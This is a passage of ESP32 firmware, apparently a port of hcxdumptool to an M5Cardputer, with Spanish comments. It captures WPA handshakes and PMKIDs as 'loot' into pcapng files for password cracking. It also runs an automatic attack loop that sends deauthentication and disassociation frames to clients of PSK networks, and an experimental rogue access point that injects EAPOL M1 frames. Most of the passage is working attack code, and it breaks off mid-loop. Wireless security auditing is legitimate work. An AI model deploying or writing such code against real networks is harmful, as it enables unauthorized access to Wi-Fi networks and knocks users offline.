    for (int i = 0; i < s_apCount; i++) {
        if (memcmp(s_aps[i].mac, mac, 6) == 0) return &s_aps[i];
    }
    return nullptr;
}

/* marca un AP como "con botín" (PMKID o handshake) para cortar su ataque */
static void markApLoot(const uint8_t *ap_mac)
{
    ap_entry_t *ap = findApExisting(ap_mac);
    if (ap != nullptr) ap->got_loot = true;
}

/* asocia un cliente a un AP ya conocido (dedup; FIFO si la mini-lista se llena). */
static void rememberApClient(const uint8_t *ap_mac, const uint8_t *client)
{
    ap_entry_t *ap = findApExisting(ap_mac);
    if (ap == nullptr) return;
    for (int i = 0; i < ap->client_count; i++) {
        if (memcmp(ap->clients[i], client, 6) == 0) return;  /* ya conocido */
    }
    if (ap->client_count < AP_CLIENTS_MAX) {
        memcpy(ap->clients[ap->client_count], client, 6);
        ap->client_count++;
    } else {
        /* lleno: descartar el más viejo (FIFO) */
        memmove(ap->clients[0], ap->clients[1], (AP_CLIENTS_MAX - 1) * 6);
        memcpy(ap->clients[AP_CLIENTS_MAX - 1], client, 6);
    }
}

static void processBeaconForAttack(const rx_pkt_t &pkt)
{
    uint8_t subtype = (pkt.data[0] >> 4) & 0x0F;
    if (subtype != 0x8) return;
    if (pkt.len < 22) return;

    ap_entry_t *ap = findAp(pkt.data + 10);  /* addr2 = BSSID */
    if (ap == nullptr) return;

    ap->channel      = freqToChannel(pkt.freq_mhz);
    ap->is_psk       = hcxpcap::beaconIsPsk(pkt.data, pkt.len);
    ap->mfp_required = hcxpcap::mfpRequired(pkt.data, pkt.len);
    ap->has_rsn      = hcxpcap::extractRsnSelectors(pkt.data, pkt.len,
                                                     ap->gcs, ap->pcs, ap->akm);
    ap->last_seen_ms = (uint32_t)millis();
    char ssid[33] = {0};
    int slen = hcxpcap::extractSsid(pkt.data, pkt.len, subtype, ssid, sizeof(ssid));
    if (slen > 0 && slen < (int)sizeof(ap->essid)) {
        memcpy(ap->essid, ssid, slen);
        ap->essid_len = (uint8_t)slen;
    }
}

static void rememberClient(const uint8_t *mac)
{
    for (uint16_t i = 0; i < s_clientCount; i++) {
        if (memcmp(s_seenClient[i], mac, 6) == 0) return;
    }
    if (s_clientCount < CLIENT_MAX) {
        memcpy(s_seenClient[s_clientCount], mac, 6);
        s_clientCount++;
    }
}

static void trackClient(const rx_pkt_t &pkt)
{
    uint8_t type = (pkt.data[0] >> 2) & 0x03;
    uint8_t subtype = (pkt.data[0] >> 4) & 0x0F;
    if (type == 0 && pkt.len >= 22) {
        /* probe req / assoc req / reassoc req: addr2 = cliente */
        if (subtype == 0x4 || subtype == 0x0 || subtype == 0x2) {
            rememberClient(pkt.data + 10);
            /* asociar el cliente al AP objetivo para el DISASSOC dirigido:
             * probe req -> addr3 = BSSID; assoc/reassoc req -> addr1 = AP. */
            const uint8_t *ap = (subtype == 0x4) ? (pkt.data + 16) : (pkt.data + 4);
            rememberApClient(ap, pkt.data + 10);
        }
    } else if (type == 2) {
        hcxpcap::eapol_info_t info;
        if (hcxpcap::parseEapol(pkt.data, pkt.len, info)) {
            rememberClient(info.mac_client);
            rememberApClient(info.mac_ap, info.mac_client);
        }
    }
}

/* dedup del custom block por cliente (solo accedido desde writerTask) */
#if APLESS_ROGUE_AP
#define ROGUE_CB_MAX 16
static uint8_t s_rogueCbWritten[ROGUE_CB_MAX][6];
static int     s_rogueCbCount = 0;

static bool rogueCbSeen(const uint8_t *client)
{
    for (int i = 0; i < s_rogueCbCount; i++) {
        if (memcmp(s_rogueCbWritten[i], client, 6) == 0) return true;
    }
    if (s_rogueCbCount < ROGUE_CB_MAX) {
        memcpy(s_rogueCbWritten[s_rogueCbCount], client, 6);
        s_rogueCbCount++;
    }
    return false;
}

/* Al ver un M2 de un cliente hacia nuestro BSSID rogue, escribe el custom
 * block (CBID 0xbad) con el metadata del ataque: AP, cliente, ANonce (el
 * nuestro), SNonce (del M2) y replay counter. Formato hcxdumptool. */
static void rogueWriteCustomBlock(const rx_pkt_t &pkt)
{
    hcxpcap::eapol_info_t info;
    if (!hcxpcap::parseEapol(pkt.data, pkt.len, info)) return;
    if (info.handshake != 2) return;                        /* solo M2 */
    if (memcmp(info.mac_ap, s_rogueBssid, 6) != 0) return;  /* hacia nosotros */
    if (rogueCbSeen(info.mac_client)) return;

    hcxpcap::custom_block_meta_t meta;
    meta.mac_ap       = s_rogueBssid;
    meta.mac_client   = info.mac_client;
    meta.anonce       = s_rogueAnonce;
    meta.snonce       = info.nonce;      /* SNonce del M2 */
    meta.replay_count = s_rogueReplay;
    hcxpcap::writeCustomBlock(fileWrite, &s_outFile, meta);
    s_outFile.flush();

    char cli[18] = {0};
    macToStr(info.mac_client, cli);
    Serial.printf("  [rogue] custom block escrito (M2 de %s)\n", cli);
}
#endif /* APLESS_ROGUE_AP */

/*---------------------------------------------------------------------------*/
/* Filtro de ESCRITURA al pcapng (writerTask): reduce el tamaño del archivo  */
/* sin tocar el tracking ni los contadores. TODO se sigue encolando y se      */
/* procesa (processBeaconForAttack, trackClient, logEapol, rogue y la UI ven  */
/* todos los frames igual); esto solo decide QUÉ se escribe a la microSD.     */
/*---------------------------------------------------------------------------*/

/* beacon / probe response: escribir solo el PRIMERO por BSSID (addr3 = BSSID
 * en ambos subtipos; el conservado trae el RSN IE que usa hcxpcapngtool).    */
#define AP_WRITTEN_MAX 256
static uint8_t  s_apWritten[AP_WRITTEN_MAX][6];
static uint32_t s_apWrittenLast[AP_WRITTEN_MAX];  /* millis() de acceso (LRU) */
static int      s_apWrittenCount = 0;

static bool bssidWritten(const uint8_t *bssid)
{
    uint32_t now = millis();
    for (int i = 0; i < s_apWrittenCount; i++) {
        if (memcmp(s_apWritten[i], bssid, 6) == 0) {
            s_apWrittenLast[i] = now;   /* refrescar LRU */
            return true;
        }
    }
    int slot;
    if (s_apWrittenCount < AP_WRITTEN_MAX) {
        slot = s_apWrittenCount++;
    } else {
        int oldest = 0;
        for (int i = 1; i < AP_WRITTEN_MAX; i++) {
            if (s_apWrittenLast[i] < s_apWrittenLast[oldest]) oldest = i;
        }
        slot = oldest;
    }
    memcpy(s_apWritten[slot], bssid, 6);
    s_apWrittenLast[slot] = now;
    return false;
}

/* assoc/reassoc req: escribir el primero por (cliente+BSSID) y SIEMPRE
 * cualquiera que traiga PMKID (evita floodear con reintentos idénticos). */
#define CLI_AP_WRITTEN_MAX 64
struct cliap_written_t {
    uint8_t client[6];
    uint8_t bssid[6];
};
static cliap_written_t s_cliApWritten[CLI_AP_WRITTEN_MAX];
static uint32_t        s_cliApLast[CLI_AP_WRITTEN_MAX];
static int             s_cliApCount = 0;

static bool cliApWritten(const uint8_t *client, const uint8_t *bssid)
{
    uint32_t now = millis();
    for (int i = 0; i < s_cliApCount; i++) {
        if (memcmp(s_cliApWritten[i].client, client, 6) == 0 &&
            memcmp(s_cliApWritten[i].bssid, bssid, 6) == 0) {
            s_cliApLast[i] = now;
            return true;
        }
    }
    int slot;
    if (s_cliApCount < CLI_AP_WRITTEN_MAX) {
        slot = s_cliApCount++;
    } else {
        int oldest = 0;
        for (int i = 1; i < CLI_AP_WRITTEN_MAX; i++) {
            if (s_cliApLast[i] < s_cliApLast[oldest]) oldest = i;
        }
        slot = oldest;
    }
    memcpy(s_cliApWritten[slot].client, client, 6);
    memcpy(s_cliApWritten[slot].bssid, bssid, 6);
    s_cliApLast[slot] = now;
    return false;
}

/* dedup de ESCRITURA de EAPOL: una copia por (AP, cliente, mensaje, replay
 * counter); para M1 (hs==1) además se distingue por los primeros 8 bytes del
 * ANonce, para no descartar un M1 cuyo ANonce es el que matchea un M2. Las
 * retransmisiones exactas se descartan para no inflar el pcapng. Tabla
 * separada de eapolAlreadyLogged (que solo evita spam en el log). Evicción
 * LRU como s_apWritten. */
#define EAPOL_WRITTEN_MAX 256
struct eapol_written_key_t {
    uint8_t  ap[6];
    uint8_t  client[6];
    uint8_t  hs;
    uint64_t replay_count;
    uint8_t  anonce[8];   /* primeros 8 bytes del ANonce (solo hs==1) */
};
static eapol_written_key_t s_eapolWritten[EAPOL_WRITTEN_MAX];
static uint32_t            s_eapolWrittenLast[EAPOL_WRITTEN_MAX];
static int                 s_eapolWrittenCount = 0;

static bool eapolAlreadyWritten(const rx_pkt_t &pkt)
{
    hcxpcap::eapol_info_t info;
    if (!hcxpcap::parseEapol(pkt.data, pkt.len, info)) return false;

    uint8_t anonce8[8] = {0};
    if (info.handshake == 1 && info.nonce != nullptr) {
        memcpy(anonce8, info.nonce, 8);
    }

    uint32_t now = millis();
    for (int i = 0; i < s_eapolWrittenCount; i++) {
        if (s_eapolWritten[i].hs == (uint8_t)info.handshake &&
            s_eapolWritten[i].replay_count == info.replay_count &&
            memcmp(s_eapolWritten[i].ap, info.mac_ap, 6) == 0 &&
            memcmp(s_eapolWritten[i].client, info.mac_client, 6) == 0 &&
            (info.handshake != 1 ||
             memcmp(s_eapolWritten[i].anonce, anonce8, 8) == 0)) {
            s_eapolWrittenLast[i] = now;
            return true;
        }
    }
    int slot;
    if (s_eapolWrittenCount < EAPOL_WRITTEN_MAX) {
        slot = s_eapolWrittenCount++;
    } else {
        int oldest = 0;
        for (int i = 1; i < EAPOL_WRITTEN_MAX; i++) {
            if (s_eapolWrittenLast[i] < s_eapolWrittenLast[oldest]) oldest = i;
        }
        slot = oldest;
    }
    memcpy(s_eapolWritten[slot].ap, info.mac_ap, 6);
    memcpy(s_eapolWritten[slot].client, info.mac_client, 6);
    s_eapolWritten[slot].hs = (uint8_t)info.handshake;
    s_eapolWritten[slot].replay_count = info.replay_count;
    memcpy(s_eapolWritten[slot].anonce, anonce8, 8);
    s_eapolWrittenLast[slot] = now;
    return false;
}

/* Decide si un paquete encolado se escribe al pcapng. */
static bool shouldWrite(const rx_pkt_t &pkt)
{
    uint8_t type    = (pkt.data[0] >> 2) & 0x03;
    uint8_t subtype = (pkt.data[0] >> 4) & 0x0F;

    /* EAPOL (datos): una copia por (AP, cliente, mensaje, replay counter); las
     * retransmisiones exactas se descartan. Aplica también al M1 rogue
     * inyectado (is_tx), que llega por la misma vía (type=DATA, LLC 0x888e). */
    if (type == 2 && hcxpcap::isEapolFrame(pkt.data, pkt.len)) {
        return !eapolAlreadyWritten(pkt);
    }

    if (pkt.is_tx) return true;   /* TX no-EAPOL (no debería ocurrir) */

    if (type != 0) return false;      /* resto de data/ctl: no se escribe */

    if (subtype == 0x4) return false; /* probe req: no aporta al hash */

    if (subtype == 0x8 || subtype == 0x5) {
        /* beacon / probe resp: primero por BSSID (addr3 = frame+16). */
        if (pkt.len < 22) return false;
        return !bssidWritten(pkt.data + 16);
    }

    if (subtype == 0x0 || subtype == 0x2) {
        /* assoc/reassoc req: primero por (cliente+BSSID), o siempre con PMKID. */
        if (pkt.len < 24) return false;
        uint8_t pmkid[16];
        if (hcxpcap::extractPmkidFromAssoc(pkt.data, pkt.len, pmkid)) return true;
        return !cliApWritten(pkt.data + 10, pkt.data + 16);
    }

    return false;
}

/* Declaración anticipada: writerTask la usa para crear el archivo perezosamente. */
static String makeFilename();

/* Writer task: drain RX queue -> EPB -> SD. Aquí sí se puede loguear. */
static void writerTask(void *arg)
{
    rx_pkt_t pkt;
    uint32_t sinceFlush = 0;
    uint32_t pktLogged  = 0;
    bool     warnedOpenFail = false;

    for (;;) {
        if (xQueueReceive(s_rxQueue, &pkt, portMAX_DELAY) != pdTRUE) continue;

        /* cierre limpio pedido por tecla ('q'): el writer es el único dueño de
         * s_outFile, así que el flush+close se hace acá y loop() espera a que
         * s_captureOpened quede en false antes de avisar en pantalla. */
        if (s_stopCapture) {
            if (s_captureOpened) {
                s_outFile.flush();
                s_outFile.close();
                s_captureOpened = false;
                Serial.println("pcapng closed (SAFE TO POWER OFF)");
            }
            continue;   /* drenar la cola sin escribir más */
        }

        uint64_t tsNs = pkt.ts_us * 1000ULL;
        if (shouldWrite(pkt)) {
            /* apertura perezosa: crear el pcapng recién ante el PRIMER paquete
             * a escribir (evita huérfanos de 300 B de setup()). */
            if (!s_captureOpened) {
                s_filename = makeFilename();
                s_outFile = SD.open(s_filename, FILE_WRITE);
                if (!s_outFile) {
                    if (!warnedOpenFail) {
                        Serial.println("WARN: no se pudo crear el archivo pcapng (reintentando)");
                        warnedOpenFail = true;
                    }
                    s_writeErr++;
                    continue;   /* reintentar en el próximo paquete */
                }
                if (!hcxpcap::writeHeader(fileWrite, &s_outFile, s_ifaceMac, SNAPLEN,
                                          "hcxdumptool-esp32 " FW_VERSION)) {
                    Serial.println("WARN: error escribiendo cabecera pcapng");
                }
                /* custom block (formato hcxdumptool): metadata en cero en pasiva */
                hcxpcap::custom_block_meta_t meta;
                hcxpcap::writeCustomBlock(fileWrite, &s_outFile, meta);
                s_outFile.flush();
                s_captureOpened = true;
                Serial.printf("capture ACTIVE -> %s\n", s_filename.c_str());
            }

            bool ok = hcxpcap::writePacket(fileWrite, &s_outFile, tsNs,
                                           pkt.freq_mhz, pkt.rssi,
                                           pkt.data, pkt.len,
                                           !pkt.is_tx);
            if (ok) {
                s_rxCount++;
            } else {
                s_writeErr++;
                s_dropped++;
            }
        }

        /* loguear detalle: primeros 40 paquetes + luego 1 de cada 100 */
        if (pktLogged < 40 || (pktLogged % 100) == 0) {
            logPacketDetail(pkt);
        }
        pktLogged++;

        /* loguear APs nuevos (beacons) */
        logNewAp(pkt);

        /* loguear PMKID del cliente (association/reassociation request) */
        logClientPmkid(pkt);

        /* trackear AP para el ataque automático */
        processBeaconForAttack(pkt);

        /* trackear clientes */
        trackClient(pkt);

        /* loguear EAPOL (handshake / PMKID) + contar botín (solo RX) */
        if (hcxpcap::isEapolFrame(pkt.data, pkt.len)) {
            logEapol(pkt);
            countLoot(pkt);
        }

#if APLESS_ROGUE_AP
        /* M2 de un cliente hacia nuestro AP rogue -> custom block (metadata) */
        rogueWriteCustomBlock(pkt);
#endif

        if (++sinceFlush >= FLUSH_EVERY) {
            s_outFile.flush();
            sinceFlush = 0;
        }
    }
}

/*---------------------------------------------------------------------------*/
static String makeFilename()
{
    for (int i = 0; i < 100; i++) {
        String name = (i == 0) ? CAPTURE_DIR "/hcxdump.pcapng"
                               : CAPTURE_DIR "/hcxdump" + String(i) + ".pcapng";
        if (!SD.exists(name)) return name;
        /* huérfano de solo prólogo (<=300 B, sin EPBs): reusar el nombre
         * borrándolo, para que FILE_WRITE lo cree de nuevo y no duplique la
         * cabecera pcapng. */
        fs::File f = SD.open(name, FILE_READ);
        if (f) {
            size_t sz = f.size();
            f.close();
            if (sz <= 300) {
                SD.remove(name);
                return name;
            }
        }
    }
    return CAPTURE_DIR "/hcxdump.pcapng";
}

static void logInit()
{
    Serial.println("=== hcxdumptool-esp32 v" FW_VERSION " ===");
    Serial.printf("chip: %s rev=%u cores=%u\n",
                  ESP.getChipModel(), (unsigned)ESP.getChipRevision(),
                  (unsigned)ESP.getChipCores());
    Serial.printf("flash: %u MB, speed=%u MHz\n",
                  (unsigned)(ESP.getFlashChipSize() / (1024 * 1024)),
                  (unsigned)ESP.getFlashChipSpeed() / 1000000u);
    Serial.printf("psram: %u bytes (free %u)\n",
                  (unsigned)ESP.getPsramSize(), (unsigned)ESP.getFreePsram());
    Serial.printf("heap free: %u bytes\n", (unsigned)ESP.getFreeHeap());
    Serial.printf("idf: %s\n", ESP.getSdkVersion());

    uint8_t mac[6] = {0};
    esp_err_t e = esp_wifi_get_mac(WIFI_IF_STA, mac);
    char m[18] = {0};
    macToStr(mac, m);
    Serial.printf("wifi MAC: %s (%s)\n", m, esp_err_to_name(e));
}

static void drawSplash()
{
    auto &d = M5Cardputer.Display;
    d.startWrite();
    d.fillScreen(TFT_BLACK);

    const char *title = "HCXDUMPTOOL";
    const char *z     = "ZerBea's";
    const char *by    = "for ESP32 by Teno";
    const char *wait  = "Please wait...";
    const char *ver   = "v" FW_VERSION;

    /* tamaño del título: lo más grande que cabe */
    int tsz = 0;
    for (int t = 1; t <= 12; t++) {
        d.setTextSize(t);
        if (d.textWidth(title) > d.width() - 8) break;
        tsz = t;
    }
    d.setTextSize(tsz > 0 ? tsz : 1);
    int titleH = d.fontHeight();
    int titleW = d.textWidth(title);
    int titleX = (d.width() - titleW) / 2;   /* izquierda de la H */

    d.setTextSize(2);
    int zH = d.fontHeight();
    int byH = d.fontHeight();

    d.setTextSize(1);
    int waitH = d.fontHeight();

    int gapZ = 4, gapBy = 6, gapW = 8, gapV = 6;
    int totalH = zH + gapZ + titleH + gapBy + byH + gapW + waitH + gapV + waitH;
    int y = (d.height() - totalH) / 2;
    if (y < 0) y = 0;

    /* ZerBea's: cyan, alineado al inicio de la H */
    d.setTextSize(2);
    d.setTextColor(TFT_CYAN, TFT_BLACK);
    d.setCursor(titleX, y);
    d.print(z);

    /* HCXDUMPTOOL: verde */
    d.setTextSize(tsz > 0 ? tsz : 1);
    d.setTextColor(TFT_GREEN, TFT_BLACK);
    d.setCursor(titleX, y + zH + gapZ);
    d.print(title);

    /* for ESP32 by Teno: naranja, centrado */
    d.setTextSize(2);
    d.setTextColor(TFT_ORANGE, TFT_BLACK);
    int byY = y + zH + gapZ + titleH + gapBy;
    d.setCursor((d.width() - d.textWidth(by)) / 2, byY);
    d.print(by);

    /* Please wait...: blanco, centrado */
    d.setTextSize(1);
    d.setTextColor(TFT_WHITE, TFT_BLACK);
    int waitY = byY + byH + gapW;
    d.setCursor((d.width() - d.textWidth(wait)) / 2, waitY);
    d.print(wait);

    /* versión: gris tenue */
    d.setTextColor(TFT_DARKGREY, TFT_BLACK);
    d.setCursor((d.width() - d.textWidth(ver)) / 2, waitY + waitH + gapV);
    d.print(ver);

    d.endWrite();
}

/* Dibuja el contenido del status sobre el destino `g` (sprite o display). */
template <typename T>
static void drawStatusContent(T &g)
{
    const int W = g.width();
    const int H = g.height();

    g.fillScreen(TFT_BLACK);

    /* --- barra superior: canal + lock + REC --- */
    g.setTextSize(2);
    g.setTextColor(TFT_CYAN, TFT_BLACK);
    g.setCursor(2, 2);
    g.printf("CH %d", s_channel);
    if (s_holdChannel) {
        g.setTextColor(TFT_YELLOW, TFT_BLACK);
        g.print("*");
    }

    /* REC a la derecha: "REC" (rojo) cuando el pcapng ya se abrió; "WAIT"
     * (ámbar) mientras espera el primer paquete. */
    g.setTextSize(1);
    g.setTextColor(TFT_WHITE, TFT_BLACK);
    const char *rec = s_captureOpened ? "REC" : "WAIT";
    int recX = W - g.textWidth(rec) - 4;
    g.setCursor(recX, 6);
    g.print(rec);
    g.fillCircle(recX - 6, 10, 3, s_captureOpened ? TFT_RED : TFT_YELLOW);

    /* --- tira de cobertura: 13 barras (canales 1..13) --- */
    uint32_t cmax = 1;
    for (int ch = 1; ch <= CHANNEL_MAX; ch++) {
        if (s_channelTime[ch] > cmax) cmax = s_channelTime[ch];
    }
    const int covY = 20;
    const int covH = 8;
    const int barW = 15;
    const int gap  = 3;
    int bx = 4;
    for (int ch = 1; ch <= CHANNEL_MAX; ch++) {
        uint32_t h = (uint32_t)covH * s_channelTime[ch] / cmax;
        if (h == 0) h = 1;   /* altura mínima visible */
        uint16_t col;
        if (ch == s_channel) col = TFT_CYAN;
        else if (s_channelTime[ch] > 0) col = TFT_GREEN;
        else col = TFT_DARKGREEN;
        g.fillRect(bx, covY + covH - (int)h, barW, (int)h, col);
        bx += barW + gap;
    }

    /* --- bloque HERO: tiles de botín --- */
    const int labelY = 34;
    const int numY   = 44;
    const int margin = 8;
    const int contentW = W - 2 * margin;
#if APLESS_ROGUE_AP
    const int ntiles = 3;
#else
    const int ntiles = 2;
#endif
    const int tileW = contentW / ntiles;

    for (int i = 0; i < ntiles; i++) {
        const char *label = "";
        uint32_t value = 0;
        if (i == 0) { label = "HANDSHAKES"; value = s_handshakeCount; }
        else if (i == 1) { label = "PMKID"; value = s_pmkidCount; }
#if APLESS_ROGUE_AP
        else { label = "ROGUE M2"; value = (uint32_t)s_rogueCbCount; }
#endif
        uint16_t col = (value > 0) ? TFT_GREEN : TFT_DARKGREY;
        int cx = margin + tileW * i + tileW / 2;

        g.setTextSize(1);
        g.setTextColor(col, TFT_BLACK);
        g.setCursor(cx - g.textWidth(label) / 2, labelY);
        g.print(label);

        g.setTextSize(3);
        g.setTextColor(col, TFT_BLACK);
        char num[12];
        snprintf(num, sizeof(num), "%lu", (unsigned long)value);
        g.setCursor(cx - g.textWidth(num) / 2, numY);
        g.print(num);
    }

    /* --- fila inventario --- */
    g.setTextSize(1);
    g.setCursor(2, 78);
    g.setTextColor(TFT_CYAN, TFT_BLACK);
    g.print("APs ");
    g.setTextColor(TFT_WHITE, TFT_BLACK);
    g.print(s_apCount);
    g.setTextColor(TFT_CYAN, TFT_BLACK);
    g.print("   STA ");
    g.setTextColor(TFT_WHITE, TFT_BLACK);
    g.print(s_clientCount);

    /* --- fila actividad (ámbar) --- */
    g.setTextColor(TFT_ORANGE, TFT_BLACK);
    g.setCursor(2, 90);
    g.printf("deauth %u", (unsigned)s_cliAtkCount);
#if APLESS_ROGUE_AP
    g.printf("  rogue a%u m1.%u", (unsigned)s_rogueAuthResp, (unsigned)s_rogueM1);
#endif

    /* --- pie de salud --- */
    uint32_t freeK = (uint32_t)(ESP.getFreeHeap() / 1024);

    /* heap en su propia línea, una fila por encima del footer (x=2) */
    g.setTextSize(1);
    g.setTextColor((freeK < 40) ? TFT_RED : TFT_DARKGREY, TFT_BLACK);
    g.setCursor(2, H - 22);
    g.printf("heap %uK", (unsigned)freeK);

    int hY = H - 10;
    g.setTextColor(TFT_DARKGREY, TFT_BLACK);
    g.setCursor(2, hY);
    g.printf("pkt %u drop ", (unsigned)s_rxCount);
    g.setTextColor((s_dropped > 0) ? TFT_RED : TFT_DARKGREY, TFT_BLACK);
    g.print((unsigned)s_dropped);
    g.setTextColor(TFT_DARKGREY, TFT_BLACK);
    g.printf(" tx %u/%u", (unsigned)s_txOk, (unsigned)s_txFail);
}

static void drawStatus()
{
    auto &d = M5Cardputer.Display;
    static M5Canvas canvas;
    static bool spriteOk = false;

    /* sprite 8bpp (~32 KB en RAM) para anti-flicker; fallback directo si OOM */
    if (!spriteOk) {
        canvas.setColorDepth(8);
        if (canvas.createSprite(d.width(), d.height()) != nullptr) {
            spriteOk = true;
        }
    }

    if (spriteOk) {
        drawStatusContent(canvas);
        canvas.pushSprite(&d, 0, 0);
    } else {
        drawStatusContent(d);
    }
}

/*---------------------------------------------------------------------------*/
void setup()
{
    Serial.begin(115200);
    delay(500);

    /* init WiFi temprano para poder leer el MAC real (si no, get_mac da zeros) */
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);

    logInit();

    M5Cardputer.begin();  /* con teclado para el wake de pantalla */
    M5Cardputer.Display.setRotation(DISPLAY_ROTATION);
    Serial.printf("display: %dx%d rotation=%d\n",
                  M5Cardputer.Display.width(), M5Cardputer.Display.height(),
                  DISPLAY_ROTATION);
    Serial.println("M5Cardputer.begin() OK");

    /* splash 4s */
    drawSplash();
    delay(4000);

    /* --- SD --- */
    SPI.begin(SD_SCK, SD_MISO, SD_MOSI, SD_CS);
    bool sdok = SD.begin(SD_CS, SPI, 25000000);
    Serial.printf("SD.begin(): %s\n", sdok ? "OK" : "FAIL");
    if (!sdok) {
        M5Cardputer.Display.setCursor(2, 20);
        M5Cardputer.Display.print("SD fail");
        Serial.println("FATAL: SD no montada. Revisar tarjeta/pines.");
        for (;;) { delay(1000); }
    }

    uint8_t ct = SD.cardType();
    Serial.printf("SD type: %s, size=%llu MB\n",
                  ct == CARD_MMC ? "MMC" : ct == CARD_SD ? "SDSC"
                  : ct == CARD_SDHC ? "SDHC" : "UNKNOWN",
                  (unsigned long long)(SD.cardSize() / (1024 * 1024)));

    /* asegurar el directorio de capturas */
    if (!SD.exists(CAPTURE_DIR)) {
        bool m = SD.mkdir(CAPTURE_DIR);
        Serial.printf("mkdir %s: %s\n", CAPTURE_DIR, m ? "OK" : "FAIL");
    } else {
        Serial.printf("dir %s: exists\n", CAPTURE_DIR);
    }

    /* MAC de la interfaz (para el pcapng). El archivo NO se abre acá: la
     * apertura es perezosa en writerTask, ante el primer paquete a escribir
     * (evita huérfanos de 300 B si la placa se resetea apenas arranca). */
    esp_wifi_get_mac(WIFI_IF_STA, s_ifaceMac);

    /* --- WiFi sniffer --- */
    esp_err_t e;
    e = esp_wifi_set_promiscuous_rx_cb(rxCallback);
    Serial.printf("set_promiscuous_rx_cb: %s\n", esp_err_to_name(e));
    e = esp_wifi_set_promiscuous(true);
    Serial.printf("set_promiscuous(true): %s\n", esp_err_to_name(e));
    e = esp_wifi_set_channel(CHANNEL_MIN, WIFI_SECOND_CHAN_NONE);
    Serial.printf("set_channel(1): %s\n", esp_err_to_name(e));
    e = esp_wifi_register_80211_tx_cb(txDoneCb);
    Serial.printf("register_tx_cb: %s\n", esp_err_to_name(e));

    /* MAC de ataque (roaming client) — localmente administrada, aleatoria */
    s_attackClientMac[0] = 0x02;
    for (int i = 1; i < 6; i++) s_attackClientMac[i] = (uint8_t)esp_random();

#if APLESS_ROGUE_AP
    /* Rogue AP: BSSID = nuestra MAC; ANONCE + replay counter UNA sola vez
     * (no se regeneran por frame). Las plantillas M1 se rellenan aquí. */
    memcpy(s_rogueBssid, s_ifaceMac, 6);
    for (int i = 0; i < 32; i++) s_rogueAnonce[i] = (uint8_t)esp_random();
    s_rogueReplay = (uint16_t)(esp_random() & 0xffff);
    s_m1wpa1Len = hcxpcap::buildEapolM1Wpa1(s_m1wpa1, s_rogueAnonce, s_rogueReplay);
    s_m1wpa2Len = hcxpcap::buildEapolM1Wpa2(s_m1wpa2, s_rogueAnonce, s_rogueReplay);
    {
        char m[18] = {0};
        macToStr(s_rogueBssid, m);
        Serial.printf("rogue AP (EXPERIMENTAL): bssid=%s replay=0x%04x\n",
                      m, (unsigned)s_rogueReplay);
    }
#endif

    s_rxQueue = xQueueCreate(RX_QUEUE_LEN, sizeof(rx_pkt_t));
    Serial.printf("rx queue: %s\n", s_rxQueue ? "OK" : "FAIL");
    if (s_rxQueue == nullptr) {
        Serial.println("FATAL: sin memoria para la cola");
        for (;;) { delay(1000); }
    }
    xTaskCreatePinnedToCore(writerTask, "writer", 16384, nullptr, 1, nullptr, 0);
}

void loop()
{
    static uint32_t lastHop   = 0;
    static uint32_t lastDraw  = 0;
    static uint32_t lastStats = 0;
    static uint32_t lastRxCount = 0;
    static uint32_t lastCoverage = 0;
    static uint8_t  chSeqIdx = 0;
    uint32_t now = millis();

#if APLESS_ROGUE_AP
    /* drenar el log de return codes esp_wifi_80211_tx del rogue AP */
    while (s_rogueTxLogR != s_rogueTxLogW) {
        rogue_txlog_t &e = s_rogueTxLog[s_rogueTxLogR];
        static const char *kname[] = {"probe", "auth", "assoc", "m1"};
        Serial.printf("  [rogue] tx=%s rc=%d (%s)\n", kname[e.kind], e.rc,
                      esp_err_to_name((esp_err_t)e.rc));
        s_rogueTxLogR = (s_rogueTxLogR + 1) % ROGUE_TXLOG_MAX;
    }
#endif

    /* pantalla: dormir a los 30s sin actividad, despertar con cualquier tecla */
    M5Cardputer.update();

    /* cierre limpio: tecla 'q' -> flush+close del pcapng (lo hace writerTask,
     * dueño de s_outFile) y aviso en pantalla para apagar sin perder el último
     * bloque a medio escribir. */
    if (M5Cardputer.Keyboard.isKeyPressed('q') || M5Cardputer.Keyboard.isKeyPressed('Q')) {
        s_stopCapture = true;
        uint32_t t0 = millis();
        while (s_captureOpened && (millis() - t0 < 1000)) {
            delay(10);
        }
        s_screenOn = true;
        M5Cardputer.Display.wakeup();
        auto &d = M5Cardputer.Display;
        d.startWrite();
        d.fillScreen(TFT_BLACK);
        d.setTextSize(2);
        d.setTextColor(TFT_GREEN, TFT_BLACK);
        d.setCursor(2, 20);
        d.print("SAFE TO POWER OFF");
        d.endWrite();
        Serial.println("SAFE TO POWER OFF");
        for (;;) { delay(1000); }
    }

    if (M5Cardputer.Keyboard.isChange()) {
        if (!s_screenOn) {
            s_screenOn = true;
            M5Cardputer.Display.wakeup();
            lastDraw = 0;  /* forzar redibujado */
        }
        s_lastActivity = now;
    }
    if (s_screenOn && (now - s_lastActivity >= 30000)) {
        s_screenOn = false;
        M5Cardputer.Display.sleep();
    }

    /* channel hopping (pausado durante el hold de EAPOL/rogue).
     * El hold se libera por timeout o por el tope duro CHANNEL_HOLD_MAX_MS. */
    if (s_holdChannel &&
        (now >= s_holdUntil || (now - s_holdStart) >= CHANNEL_HOLD_MAX_MS)) {
        s_holdChannel = false;
    }
    if (!s_holdChannel && (now - lastHop >= CHANNEL_DWELL_MS)) {
        /* acumular el tiempo de permanencia en el canal actual antes de hopear */
        s_channelTime[s_channel] += (now - lastHop);
        lastHop = now;
        s_channel = CH_SEQ[chSeqIdx];
        chSeqIdx = (uint8_t)((chSeqIdx + 1) % (sizeof(CH_SEQ) / sizeof(CH_SEQ[0])));
        esp_err_t e = esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
        if (e != ESP_OK) {
            Serial.printf("set_channel(%d): %s\n", s_channel, esp_err_to_name(e));
        }
    }

#if AUTO_ATTACK
    /* ataque automático: auth+assoc (PMKID AP-less) + NULL keepalive + disassoc
     * y deauth dirigidos a APs PSK. Los APs que exigen PMF no reciben
     * disassoc/deauth (se rechaza). */
    for (int i = 0; i < s_apCount; i++) {
        ap_entry_t &ap = s_aps[i];
        if (ap.channel != s_channel) continue;
        if (!ap.is_psk) continue;
        if (ap.essid_len == 0) continue;        /* ESSID oculto: no atacar */
        if (ap.got_loot) continue;              /* ya entregó PMKID/handshake */

        /* reset del presupuesto de ataque tras ATTACK_BUDGET_RESET_MS sin atacar */
        if (now - ap.last_attack >= ATTACK_BUDGET_RESET_MS) {
            ap.attack_count = 0;
        }
        if (ap.attack_count >= ATTACK_BUDGET_MAX) continue;

